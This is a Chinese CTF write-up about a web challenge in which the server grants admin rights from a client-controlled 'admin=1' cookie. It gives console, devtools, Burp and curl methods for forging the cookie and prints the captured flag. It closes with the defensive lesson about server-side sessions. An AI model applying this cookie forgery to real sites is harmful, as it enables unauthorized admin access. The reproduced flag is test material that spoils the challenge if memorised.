# Cookie 欺骗

- **原理**：身份标识（`admin`）直接明文存在 Cookie 里，取值 `0/1` 由客户端可控；服务器只信浏览器传来的这个数字判断身份，把 `admin=0` 改成 `admin=1` 即可冒充管理员。
- **条件**：服务端未用服务端 session 保存身份，而是直接读取并信任客户端 Cookie 中的权限标识。
- **适用场景**：页面按 Cookie / 请求参数中的等级、角色字段判断权限，修改该字段后访问受限功能。

## 题目信息

- **分类**：Web → Cookie 欺骗（提示：Cookie 欺骗、认证、伪造）
- **目标**：冒充管理员，拿到 flag。
- **页面提示**：`hello guest. only admin can get flag.`（访客提示，只有管理员能拿到 flag）。

## 现象：只有 admin 能看 flag

打开首页，页面显示：

```text
hello guest. only admin can get flag.
```

用工具看响应头，关键在这一行：

```http
Set-Cookie: admin=0
```

服务器主动下发了一个 cookie：`admin=0`——`0` 代表“你不是管理员（guest）”。

## 核心原理：Cookie 是客户端可控的

Cookie 存在浏览器里，每次请求都会带上，服务器靠它判断你是谁。本题逻辑大致如下（伪代码）：

```php
if ($_COOKIE['admin'] == 1) {
    echo $flag;              // 管理员 → 给 flag
} else {
    echo "hello guest. only admin can get flag.";  // 访客 → 拒绝
}
```

漏洞在于：`admin` 这个身份标识直接放在 cookie 里，而且是明文数字 `0/1`。cookie 存在浏览器端，用户可以随意修改。于是只要把 `admin=0` 改成 `admin=1`，服务器就以为你是管理员，直接吐出 flag。这就是 Cookie 欺骗（伪造身份）。

> 比方：游乐园给你发了张“访客”胸牌（`admin=0`），你拿笔把“访客”涂成“管理员”（`admin=1`），门口保安只看胸牌不看脸，就放你进 VIP 区了。

## 解题步骤

### 方法 A —— 浏览器控制台改 cookie（最快）

1. 打开靶机首页，按 F12 打开开发者工具；
2. 点 Console / 控制台标签；
3. 输入这一行，回车：

   ```js
   document.cookie = "admin=1"
   ```

4. 刷新页面（F5）——现在你是“管理员”了，页面直接显示 flag。

> 如果控制台输 `document.cookie` 不支持，用下面的 Application 方法。

### 方法 B —— 开发者工具 Application / 存储面板

1. F12 → 点 Application / 应用程序（Edge 里可能叫“存储”）；
2. 左侧展开 Cookies → 你的域名；
3. 找到 `admin` 这一项，把值从 `0` 改成 `1`；
4. 刷新页面，flag 出现。

### 方法 C —— 抓包改包（Burp）

1. Burp 开启拦截，浏览器访问首页；
2. 在抓到的请求里，把请求头改成：

   ```http
   Cookie: admin=1
   ```

3. Forward 放行，响应里就是 flag。

## 命令行验证（可选）

```bash
curl -H "Cookie: admin=1" "http://challenge-xxx:10800/"
```

直接返回 flag：

```text
ctfhub{e4225f2694c5c617b502e671}
```

## 考点总结

1. **改完 cookie 一定要刷新页面**，让服务器用新 cookie 重新判断身份。
2. **cookie 值就是数字 `1`**，不是 `true`、`admin` 之类的。
3. **如果改了没反应**，确认改的是当前域名下的 cookie，别改错域名。
4. **本质是信任了客户端可控的数据**——真正的认证应放在服务端 session 里，而不是信浏览器传来的一个数字。

- **Flag**：`________`
